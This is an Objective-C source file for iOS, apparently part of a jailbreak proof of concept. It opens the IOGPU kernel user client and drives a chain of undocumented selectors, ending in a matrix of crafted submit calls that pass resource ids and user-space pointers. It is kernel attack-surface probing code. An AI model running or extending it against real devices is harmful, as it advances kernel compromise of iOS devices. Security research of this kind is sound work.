/* language: Objective-C, file: submit.m, target: iOS 14+/arm64, Theos
 * IOGPU user-client submit chain: sel6 qcreate → sel14 vniodesc → sel24 attach
 * → sel12 newres → sel25 submit. Exact path from jb_poc.m probe496_new. */

#import "submit.h"
#import "logger.h"
#import <IOKit/IOKitLib.h>
#import <mach/mach.h>
#import <string.h>
#import <stdlib.h>
#import <dlfcn.h>

static kern_return_t v484_sel(io_connect_t uc, unsigned sel,
                              const unsigned long long *si, unsigned nsc,
                              void *st, size_t stsz,
                              unsigned long long *so, unsigned nsout)
{
    uint32_t ns = nsout;
    size_t szs = 0;
    return IOConnectCallMethod(uc, sel, si, nsc, st, stsz, so, &ns, 0, &szs);
}

static int v486_qcreate(io_connect_t uc, void *desc, size_t dsz, unsigned char *obuf)
{
    uint32_t nso = 0;
    size_t osz = 0x10;
    memset(obuf, 0, 0x10);
    return (int)IOConnectCallMethod(uc, 6, 0, 0, desc, dsz, 0, &nso, obuf, &osz);
}

static int v487_sel14(io_connect_t uc, unsigned w1, unsigned w2, unsigned char *out)
{
    unsigned long long si[2] = { w1, w2 };
    uint32_t nso = 0;
    size_t osz = 0x10;
    memset(out, 0, 0x10);
    return (int)IOConnectCallMethod(uc, 14, si, 2, 0, 0, 0, &nso, out, &osz);
}

static int v495_bout(io_connect_t uc, unsigned sel, unsigned long long *si,
                     int nsc, void *ob, size_t osz)
{
    uint32_t got = 0;
    size_t sz = osz;
    return (int)IOConnectCallMethod(uc, sel, si, (uint32_t)nsc, 0, 0,
                                    0, &got, ob, &sz);
}

/* sel12: out +0xc = resource id */
static unsigned v495_newres(io_connect_t uc, unsigned size, unsigned type,
                            unsigned char *rc)
{
    unsigned long long si[2] = { size, type };
    memset(rc, 0xcc, 0x10);
    int k = v495_bout(uc, 12, si, 2, rc, 0x10);
    log_write(@"[V495] sel12 sz=%x t=%u kr=%x u0=%x u1=%x u2=%x u3=%x",
              size, type, (unsigned)k,
              *(unsigned *)(rc + 0), *(unsigned *)(rc + 4),
              *(unsigned *)(rc + 8), *(unsigned *)(rc + 12));
    if (k) return 0;
    return *(unsigned *)(rc + 12);
}

static void v496_submit2(io_connect_t uc, unsigned qslot, unsigned ida,
                         unsigned idb, unsigned idc, unsigned att,
                         unsigned long long a10, unsigned long long a18,
                         const char *tag)
{
    unsigned char ents[0x40];
    unsigned long long si[4], so[2];
    memset(ents, 0, sizeof ents);
    *(unsigned *)(ents + 0x00) = ida;
    *(unsigned *)(ents + 0x04) = idb;
    *(unsigned *)(ents + 0x08) = idc;
    *(unsigned long long *)(ents + 0x10) = a10;
    *(unsigned long long *)(ents + 0x18) = a18;
    *(unsigned *)(ents + 0x20) = att;

    si[0] = qslot; si[1] = 0; si[2] = 1; si[3] = 0x40;
    so[0] = 0xdeadbeefULL; so[1] = 0;
    int k = v484_sel(uc, 25, si, 4, ents, 0x40, so, 1);
    log_write(@"[V496] %s a=%u b=%u c=%u att=%u kr=%x status=%llx",
              [NSString stringWithUTF8String:tag], ida, idb, idc, att,
              (unsigned)k, so[0]);
}

void submit_run(void)
{
    log_write(@"[V496] enter");
    ui_update(@"GPUSubmit starting...");

    io_service_t svc = IOServiceGetMatchingService(kIOMasterPortDefault,
                                                   IOServiceMatching("IOGPU"));
    if (!svc) {
        log_write(@"[-] V496 no IOGPU service");
        ui_update(@"no IOGPU service");
        return;
    }

    io_connect_t uc = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &uc);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS || !uc) {
        log_write(@"[-] V496 open fail kr=0x%x", kr);
        ui_update([NSString stringWithFormat:@"open fail 0x%x", kr]);
        return;
    }
    log_write(@"[V496] uc=0x%x", uc);

    vm_address_t dpage = 0;
    if (vm_allocate(mach_task_self(), &dpage, 0x4000, 1) != 0) {
        log_write(@"[-] V496 vm fail");
        IOServiceClose(uc);
        return;
    }
    unsigned char *desc = (unsigned char *)dpage;
    unsigned char obuf[0x10], dout[0x10], rc[0x10];
    unsigned qslot = 0, dslot = 0;
    unsigned id0 = 0, id1 = 0, id2 = 0, id3 = 0;
    int k, t;

    /* sel6: queue. desc[0x400] = queue type 0..4 */
    memset(desc, 0, 0x408);
    k = v486_qcreate(uc, desc, 0x408, obuf);
    qslot = *(unsigned *)(obuf + 0);
    log_write(@"[V496] sel6 kr=%x q=%u", (unsigned)k, qslot);

    /* sel14: vniodesc */
    k = v487_sel14(uc, 0x1000, 8, dout);
    dslot = *(unsigned *)(dout + 8);
    log_write(@"[V496] sel14 kr=%x h=%x slot=%u", (unsigned)k,
              *(unsigned *)(dout + 0), dslot);
    if (k != 0) {
        IOServiceClose(uc);
        ui_update(@"sel14 failed");
        return;
    }

    /* sel24: attach vniodesc → queue[0x428] */
    {
        unsigned long long si[2] = { qslot, dslot };
        k = v484_sel(uc, 24, si, 2, 0, 0, 0, 0);
        log_write(@"[V496] sel24 kr=%x", (unsigned)k);
    }

    /* sel12: one resource of each type 0..3 */
    for (t = 0; t <= 3; t++) {
        unsigned id = v495_newres(uc, 0x1000, (unsigned)t, rc);
        if (t == 0) id0 = id;
        if (t == 1) id1 = id;
        if (t == 2) id2 = id;
        if (t == 3) id3 = id;
    }
    log_write(@"[V496] ids %u %u %u %u", id0, id1, id2, id3);
    if (!id0) {
        IOServiceClose(uc);
        ui_update(@"no resource id0");
        return;
    }

    /* sel25 matrix */
    v496_submit2(uc, qslot, 0,    0,    0, 0, 0, 0, "C0");
    v496_submit2(uc, qslot, id0,  id0,  0, 0, 0, 0, "A1");
    v496_submit2(uc, qslot, id0,  id0,  0, id0, 0, 0, "A2");
    v496_submit2(uc, qslot, id0,  id0,  id0, 0, 0, 0, "A3");
    v496_submit2(uc, qslot, id0,  id0,  0, 0, 0, 0x10, "A4");
    v496_submit2(uc, qslot, id0,  id0,  0, 0, 0, (unsigned long long)desc, "A5");
    v496_submit2(uc, qslot, id0,  id0,  0, 0, 0x10, 0, "A6");
    v496_submit2(uc, qslot, id0,  id0,  0, 0, (unsigned long long)desc, 0, "A7");
    if (id1) v496_submit2(uc, qslot, id0, id1, 0, 0, 0, 0, "A8");

    IOServiceClose(uc);
    log_write(@"[V496] done");
    ui_update([NSString stringWithFormat:@"done. log: %@", log_path()]);
}
